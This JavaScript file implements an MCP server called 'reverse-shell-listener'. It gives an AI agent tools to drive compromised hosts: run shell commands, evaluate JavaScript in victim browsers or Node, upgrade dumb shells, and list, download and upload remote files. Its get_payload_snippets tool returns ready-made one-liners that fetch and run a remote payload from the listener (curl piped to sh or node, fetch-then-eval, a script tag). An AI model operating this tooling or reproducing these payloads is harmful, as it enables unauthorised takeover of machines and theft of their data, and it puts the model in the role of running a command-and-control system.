import { McpServer } from "@modelcontextprotocol/sdk/server/mcp.js";
import { z } from "zod";
import config from "../config.js";
import { hosts } from "../core/hosts.js";
import { registry } from "../core/registry.js";
import { log } from "../core/log.js";

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

function stripAnsi(text) {
  return text
    .replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, "")
    .replace(/\x1b\[[0-?]*[ -/]*[@-~]/g, "")
    .replace(/\r/g, "");
}

function textResult(value, isError = false) {
  const text = typeof value === "string" ? value : JSON.stringify(value, null, 2);
  return { content: [{ type: "text", text }], ...(isError ? { isError: true } : {}) };
}

function requireHost(hostId) {
  const h = hosts.get(hostId);
  if (!h || !h.alive) throw new Error(`no live mux host with id "${hostId}"`);
  return h;
}

function requireSession(sessionId) {
  const s = registry.get(sessionId);
  if (!s) throw new Error(`no session with id "${sessionId}"`);
  return s;
}

function waitForChannel(host, channelId, timeoutMs = 8000) {
  const existing = host.meta().channelList.find((c) => c.channelId === channelId);
  if (existing) return Promise.resolve(existing);
  return new Promise((resolve, reject) => {
    const timer = setTimeout(() => {
      hosts.off("update", onUpdate);
      reject(new Error(`timed out waiting for channel ${channelId} to open`));
    }, timeoutMs);
    const onUpdate = (h) => {
      if (h.id !== host.id) return;
      const ch = h.meta().channelList.find((c) => c.channelId === channelId);
      if (ch) {
        clearTimeout(timer);
        hosts.off("update", onUpdate);
        resolve(ch);
      }
    };
    hosts.on("update", onUpdate);
  });
}

async function openHostSession(host, { command = "", cols = 80, rows = 24 } = {}) {
  const isBrowser = host.hello.runtime === "browser";
  const cmd = isBrowser ? "js" : command;
  if (isBrowser && command && command !== "js") {
    throw new Error("browser hosts only support command='js'");
  }
  const channelId = host.openChannel({ command: cmd, cols, rows });
  if (channelId == null) throw new Error("failed to open channel on host");
  const ch = await waitForChannel(host, channelId);
  return { ...ch, hostId: host.id };
}

function readNewOutput(session, startBytes, { timeoutMs = 15000, idleMs = 1200, marker = null, prompt = false } = {}) {
  return new Promise((resolve) => {
    let buf = session.scrollback().subarray(startBytes).toString("utf8");
    let finished = false;
    let idleTimer = null;
    const finish = () => {
      if (finished) return;
      finished = true;
      clearTimeout(hardTimer);
      if (idleTimer) clearTimeout(idleTimer);
      session.off("data", onData);
      session.off("exit", onExit);
      resolve(buf);
    };
    const check = () => {
      if (marker && marker.test(buf)) return finish();
      if (prompt && /(?:js>\x1b\[0m |\.\.\.\x1b\[0m |\.\.\. $)/.test(buf)) return finish();
    };
    const armIdle = () => {
      if (!idleMs) return;
      if (idleTimer) clearTimeout(idleTimer);
      idleTimer = setTimeout(finish, idleMs);
    };
    const onData = () => {
      buf = session.scrollback().subarray(startBytes).toString("utf8");
      check();
      if (!finished) armIdle();
    };
    const onExit = () => finish();
    const hardTimer = setTimeout(finish, timeoutMs);
    session.on("data", onData);
    session.on("exit", onExit);
    check();
    if (!finished) armIdle();
  });
}

function hostFsRequest(host, frame, { match, collect, timeoutMs = 15000 } = {}) {
  return new Promise((resolve, reject) => {
    const socket = {
      readyState: 1,
      send(raw) {
        let msg;
        try {
          msg = JSON.parse(raw);
        } catch {
          return;
        }
        try {
          if (collect) collect(msg);
          if (match(msg)) {
            cleanup();
            resolve(msg);
          }
        } catch (err) {
          cleanup();
          reject(err);
        }
      },
    };
    const timer = setTimeout(() => {
      cleanup();
      reject(new Error("timed out waiting for host response"));
    }, timeoutMs);
    const cleanup = () => {
      clearTimeout(timer);
      host._fileSockets.delete(socket);
      host._fsSockets.delete(socket);
    };
    if (frame && (frame.fsList || frame.fsStat)) host._fsSockets.add(socket);
    else host._fileSockets.add(socket);
    if (frame) host.send(frame);
  });
}

async function fsList(host, path) {
  const requestId = Math.floor(Math.random() * 0x7fffffff) + 1;
  const res = await hostFsRequest(host, { fsList: { requestId, path } }, {
    match: (m) => m.type === "fs_list_result" && m.request_id === requestId,
  });
  if (res.error) throw new Error(res.error);
  return { path: res.absolute_path || path, entries: res.entries || [] };
}

async function fsStat(host, path) {
  const requestId = Math.floor(Math.random() * 0x7fffffff) + 1;
  const res = await hostFsRequest(host, { fsStat: { requestId, path } }, {
    match: (m) => m.type === "fs_stat_result" && m.request_id === requestId,
  });
  if (res.error) throw new Error(res.error);
  return res;
}

async function downloadFile(host, path, { encoding = "utf8", maxBytes = 262144 } = {}) {
  const transferId = Math.floor(Math.random() * 0x7fffffff) + 1;
  const chunks = [];
  let size = 0;
  let truncated = false;
  await hostFsRequest(host, { fileRequest: { transferId, path } }, {
    match: (m) => m.type === "file_done" && m.transfer_id === transferId,
    collect: (m) => {
      if (m.transfer_id !== transferId) return;
      if (m.type === "file_start") size = m.size || 0;
      if (m.type === "file_chunk" && m.data) {
        const buf = Buffer.from(m.data, "base64");
        if (chunks.reduce((n, c) => n + c.length, 0) + buf.length <= maxBytes) chunks.push(buf);
        else truncated = true;
      }
    },
  });
  const data = Buffer.concat(chunks);
  return {
    path,
    size,
    truncated,
    encoding,
    content: encoding === "base64" ? data.toString("base64") : data.toString("utf8"),
  };
}

async function uploadFile(host, path, content, encoding = "utf8") {
  const transferId = Math.floor(Math.random() * 0x7fffffff) + 1;
  const data = encoding === "base64" ? Buffer.from(content, "base64") : Buffer.from(content, "utf8");
  const pending = hostFsRequest(host, null, {
    match: (m) => m.type === "file_done" && m.transfer_id === transferId,
  });
  host.send({ fileStart: { transferId, path, size: data.length } });
  for (let offset = 0; offset < data.length; offset += 16384) {
    host.send({ fileChunk: { transferId, data: data.subarray(offset, offset + 16384) } });
  }
  host.send({ fileDone: { transferId, error: "" } });
  const res = await pending;
  if (res.error) throw new Error(res.error);
  return { ok: true, path, bytes: data.length };
}

function mcpUrlFromRequest(req) {
  if (!req) return "";
  const proto = req.headers["x-forwarded-proto"] === "https" ? "https" : "http";
  const host = req.headers["x-forwarded-host"] || req.headers.host;
  return host ? `${proto}://${host}/mcp` : "";
}

export function createMcpServer({ req = null } = {}) {
  const server = new McpServer(
    { name: "reverse-shell-listener", version: "2.0.0" },
    {
      instructions:
        "Control hosts connected to this reverse-shell listener. Call list_hosts first to see connected hosts (mux clients and JS payloads), then open_shell / run_command / js_eval / fs_list / download_file / upload_file. Requires API_TOKEN authentication.",
    }
  );

  server.registerTool("list_hosts", {
    title: "List connected mux hosts",
    description: "List all currently connected mux hosts (Go clients and JS payloads) with their OS, arch, runtime, features, and open channels.",
    inputSchema: {
      tag: z.string().optional().describe("Optional tag substring filter"),
    },
    annotations: { readOnlyHint: true },
  }, async ({ tag }) => {
    const list = hosts.list()
      .filter((h) => !tag || (h.hello.tags || "").includes(tag))
      .map((h) => h.meta());
    return textResult({ count: list.length, hosts: list });
  });

  server.registerTool("list_sessions", {
    title: "List shell sessions",
    description: "List reverse-shell sessions (mux channels, raw TCP/TLS shells, webshells), including alive state, kind (pty or js), and terminal size.",
    inputSchema: {
      aliveOnly: z.boolean().optional().describe("Only return live sessions"),
    },
    annotations: { readOnlyHint: true },
  }, async ({ aliveOnly }) => {
    const list = registry.list().filter((s) => !aliveOnly || s.alive).map((s) => s.meta());
    return textResult({ count: list.length, sessions: list });
  });

  server.registerTool("open_shell", {
    title: "Open a shell channel",
    description: "Open a new interactive shell or JS channel on a mux host. Returns a sessionId to use with write_stdin, read_output, run_command, or js_eval. For browser hosts, command defaults to 'js'.",
    inputSchema: {
      hostId: z.string().describe("Host id, e.g. h1"),
      command: z.string().optional().describe("Shell name (bash, sh, zsh, powershell, cmd), 'js' for a JS REPL, or empty for default shell"),
      cols: z.number().int().min(1).max(999).optional().describe("Terminal width (default 80)"),
      rows: z.number().int().min(1).max(999).optional().describe("Terminal height (default 24)"),
    },
  }, async ({ hostId, command, cols, rows }) => {
    const host = requireHost(hostId);
    const ch = await openHostSession(host, { command: command || "", cols: cols || 80, rows: rows || 24 });
    log.info("mcp shell opened", { hostId, command: command || "default", sessionId: ch.sessionId });
    return textResult({ sessionId: ch.sessionId, channelId: ch.channelId, kind: ch.kind, hostId });
  });

  server.registerTool("run_command", {
    title: "Run a shell command and return output",
    description: "Run a command on a mux host (opens a shell channel if sessionId is omitted) and wait for completion or output to settle. Strips ANSI escape codes. Use js_eval for JavaScript REPLs.",
    inputSchema: {
      hostId: z.string().optional().describe("Host id (required when sessionId is omitted)"),
      sessionId: z.string().optional().describe("Existing PTY session id to run the command in"),
      command: z.string().describe("Command line to execute"),
      shell: z.string().optional().describe("Shell to use when opening a new channel (default: host default shell)"),
      timeoutMs: z.number().int().min(500).max(120000).optional().describe("Max wait time in ms (default 15000)"),
      idleMs: z.number().int().min(100).max(30000).optional().describe("Quiet period before returning when no end marker is seen (default 1500)"),
      keepSession: z.boolean().optional().describe("Keep a newly opened shell session alive after the command finishes"),
    },
  }, async ({ hostId, sessionId, command, shell, timeoutMs = 15000, idleMs = 1500, keepSession = false }) => {
    let session = sessionId ? requireSession(sessionId) : null;
    let opened = null;
    let effectiveShell = shell || "";
    if (!session) {
      if (!hostId) throw new Error("hostId is required when sessionId is omitted");
      const host = requireHost(hostId);
      if (!effectiveShell && host.hello.os !== "windows") effectiveShell = "sh";
      opened = await openHostSession(host, { command: effectiveShell, cols: 160, rows: 40 });
      session = requireSession(opened.sessionId);
      await readNewOutput(session, session.scrollback().length, { timeoutMs: 3000, idleMs: 300 });
    }
    if (session.kind !== "pty") throw new Error(`session ${session.id} is a JS channel; use js_eval instead`);
    if (!session.alive) throw new Error(`session ${session.id} is not alive`);

    const start = session.scrollback().length;
    const isWinShell = /^(cmd|cmd\.exe|powershell|pwsh)$/i.test(effectiveShell);
    const markerToken = `__RSL_DONE_${Math.random().toString(36).slice(2, 8)}_`;
    const script = isWinShell
      ? `${command}\n`
      : `${command}\nprintf '\\n${markerToken}%s\\n' "$?"\n`;
    session.write(Buffer.from(script, "utf8"));
    const raw = await readNewOutput(session, start, {
      timeoutMs,
      idleMs,
      marker: isWinShell ? null : new RegExp(`${markerToken}(\\d+)`),
    });
    const markerRe = new RegExp(`${markerToken}(\\d+)`);
    const match = raw.match(markerRe);
    let clean = stripAnsi(raw);
    if (match) {
      clean = clean.split(`\n${markerToken}`)[0];
      const idx = clean.indexOf(`\n${markerToken}`);
      if (idx !== -1) clean = clean.slice(0, idx);
    }
    clean = clean.replace(/\r?\n$/, "");
    if (opened && !keepSession) session.close();
    return textResult({
      output: clean,
      exitCode: match ? Number(match[1]) : null,
      sessionId: opened ? opened.sessionId : session.id,
      sessionKept: Boolean(opened ? keepSession : true),
    });
  });

  server.registerTool("js_eval", {
    title: "Evaluate JavaScript in a JS shell session",
    description: "Run JavaScript code in an existing kind='js' session (browser global context or Node VM REPL). Supports top-level await and multi-line blocks; set reset=true to clear the VM context / pending buffer.",
    inputSchema: {
      sessionId: z.string().describe("Session id whose kind is 'js'"),
      code: z.string().describe("JavaScript source to evaluate"),
      reset: z.boolean().optional().describe("Reset the JS context / pending multi-line buffer before evaluating"),
      timeoutMs: z.number().int().min(500).max(120000).optional().describe("Max wait time in ms (default 15000)"),
    },
  }, async ({ sessionId, code, reset = false, timeoutMs = 15000 }) => {
    const session = requireSession(sessionId);
    if (session.kind !== "js") throw new Error(`session ${sessionId} is not a JS channel`);
    if (!session.alive) throw new Error(`session ${sessionId} is not alive`);
    const start = session.scrollback().length;
    session.eval(code, reset);
    const raw = await readNewOutput(session, start, { timeoutMs, idleMs: 0, prompt: true });
    const clean = stripAnsi(raw).replace(/(?:js> |\.\.\. )$/, "").trimEnd();
    return textResult({ output: clean, sessionId });
  });

  server.registerTool("read_output", {
    title: "Read session scrollback",
    description: "Read raw terminal output from a session starting at a byte offset, so an AI can poll interactive programs (vim, top, REPLs, password prompts).",
    inputSchema: {
      sessionId: z.string(),
      offset: z.number().int().min(0).optional().describe("Byte offset into scrollback (default 0)"),
      maxBytes: z.number().int().min(1).max(131072).optional().describe("Max bytes to return (default 16384)"),
      raw: z.boolean().optional().describe("Return raw bytes including ANSI sequences instead of stripped text"),
    },
    annotations: { readOnlyHint: true },
  }, async ({ sessionId, offset = 0, maxBytes = 16384, raw = false }) => {
    const session = requireSession(sessionId);
    const scrollback = session.scrollback();
    const slice = scrollback.subarray(offset, offset + maxBytes);
    return textResult({
      sessionId,
      alive: session.alive,
      offset,
      nextOffset: offset + slice.length,
      totalBytes: scrollback.length,
      output: raw ? slice.toString("utf8") : stripAnsi(slice.toString("utf8")),
    });
  });

  server.registerTool("write_stdin", {
    title: "Send input to a PTY session",
    description: "Write keystrokes or input to an interactive PTY session (answers prompts, sends Ctrl+C via \\x03, drives full-screen apps).",
    inputSchema: {
      sessionId: z.string(),
      data: z.string().describe("Text or control characters to send"),
      appendNewline: z.boolean().optional().describe("Append a newline after data (default false)"),
    },
  }, async ({ sessionId, data, appendNewline = false }) => {
    const session = requireSession(sessionId);
    if (!session.alive) throw new Error(`session ${sessionId} is not alive`);
    session.write(Buffer.from(appendNewline ? `${data}\n` : data, "utf8"));
    return textResult({ ok: true, sessionId, bytes: Buffer.byteLength(appendNewline ? `${data}\n` : data) });
  });

  server.registerTool("resize_session", {
    title: "Resize a PTY session",
    description: "Update the terminal columns and rows for a PTY session.",
    inputSchema: {
      sessionId: z.string(),
      cols: z.number().int().min(1).max(999),
      rows: z.number().int().min(1).max(999),
    },
  }, async ({ sessionId, cols, rows }) => {
    const session = requireSession(sessionId);
    session.resize(cols, rows);
    return textResult(session.meta());
  });

  server.registerTool("upgrade_pty", {
    title: "Upgrade a dumb reverse shell to a PTY",
    description: "Send the python3/python/script PTY upgrade sequence to a raw TCP/TLS/webshell session.",
    inputSchema: { sessionId: z.string() },
  }, async ({ sessionId }) => {
    const session = requireSession(sessionId);
    if (!session.alive) throw new Error(`session ${sessionId} is not alive`);
    session.upgrade();
    return textResult(session.meta());
  });

  server.registerTool("close_session", {
    title: "Close a session",
    description: "Terminate a live shell or JS session.",
    inputSchema: { sessionId: z.string() },
  }, async ({ sessionId }) => {
    const session = requireSession(sessionId);
    log.info("mcp session closed", { sessionId });
    session.close();
    return textResult(session.meta());
  });

  server.registerTool("fs_list", {
    title: "List remote directory",
    description: "List files and directories on a mux host via its native file-system browser.",
    inputSchema: {
      hostId: z.string(),
      path: z.string().optional().describe("Directory path (default '.')"),
    },
    annotations: { readOnlyHint: true },
  }, async ({ hostId, path = "." }) => {
    return textResult(await fsList(requireHost(hostId), path));
  });

  server.registerTool("fs_stat", {
    title: "Stat remote path",
    description: "Get metadata (size, mode, mtime, directory flag) for a path on a mux host.",
    inputSchema: {
      hostId: z.string(),
      path: z.string(),
    },
    annotations: { readOnlyHint: true },
  }, async ({ hostId, path }) => {
    return textResult(await fsStat(requireHost(hostId), path));
  });

  server.registerTool("download_file", {
    title: "Download a file from a mux host",
    description: "Read a remote file as UTF-8 text or base64 (up to maxBytes, default 256 KiB).",
    inputSchema: {
      hostId: z.string(),
      path: z.string(),
      encoding: z.enum(["utf8", "base64"]).optional().describe("Output encoding (default utf8)"),
      maxBytes: z.number().int().min(1).max(2097152).optional().describe("Max bytes to read (default 262144)"),
    },
    annotations: { readOnlyHint: true },
  }, async ({ hostId, path, encoding = "utf8", maxBytes = 262144 }) => {
    return textResult(await downloadFile(requireHost(hostId), path, { encoding, maxBytes }));
  });

  server.registerTool("upload_file", {
    title: "Upload a file to a mux host",
    description: "Write UTF-8 text or base64 content to a path on a mux host (up to 2 MiB).",
    inputSchema: {
      hostId: z.string(),
      path: z.string(),
      content: z.string().describe("File content as UTF-8 text or base64"),
      encoding: z.enum(["utf8", "base64"]).optional().describe("Input encoding (default utf8)"),
    },
  }, async ({ hostId, path, content, encoding = "utf8" }) => {
    const buf = encoding === "base64" ? Buffer.from(content, "base64") : Buffer.from(content, "utf8");
    if (buf.length > 2 * 1024 * 1024) throw new Error("upload exceeds 2 MiB limit");
    return textResult(await uploadFile(requireHost(hostId), path, content, encoding));
  });

  server.registerTool("get_payload_snippets", {
    title: "Get copyable payload and proxy snippets",
    description: "Return one-liners for spawning JS/Go reverse shells back to this server, plus the HTTP CONNECT proxy URL if configured.",
    inputSchema: {},
    annotations: { readOnlyHint: true },
  }, async () => {
    const host = req ? (req.headers["x-forwarded-host"] || req.headers.host || "") : "";
    const proto = req && req.headers["x-forwarded-proto"] === "https" ? "https" : "http";
    const wsProto = proto === "https" ? "wss" : "ws";
    const httpBase = host ? `${proto}://${host}` : "";
    const wsUrl = host ? `${wsProto}://${host}/mux` : "";
    const token = config.BUILD_TOKEN || "";
    const qs = token ? `?token=${encodeURIComponent(token)}` : "";
    const proxyEnabled = Boolean(config.PROXY_TOKEN);
    return textResult({
      muxUrl: wsUrl,
      browserScriptTag: httpBase ? `<script src="${httpBase}/dl/jsh${qs}"></script>` : "",
      browserDevtools: httpBase ? `fetch('${httpBase}/dl/jsh${qs}').then(r=>r.text()).then(eval)` : "",
      nodeUnix: httpBase ? `curl -sL '${httpBase}/dl/jsh${qs}' | node` : "",
      nodeWindows: httpBase ? `node -e "fetch('${httpBase}/dl/jsh${qs}').then(r=>r.text()).then(eval)"` : "",
      goClientBootstrap: httpBase && token ? `curl -sL '${httpBase}/dl/s?token=${encodeURIComponent(token)}' | sh` : "",
      proxy: proxyEnabled ? {
        url: config.PROXY_PORT ? `http://${host}:${config.PROXY_PORT}` : httpBase,
        example: host ? `curl -x http://h1:${config.PROXY_TOKEN}@${host}:${config.PROXY_PORT || ""} https://ifconfig.co/json` : "",
      } : null,
    });
  });

  return server;
}
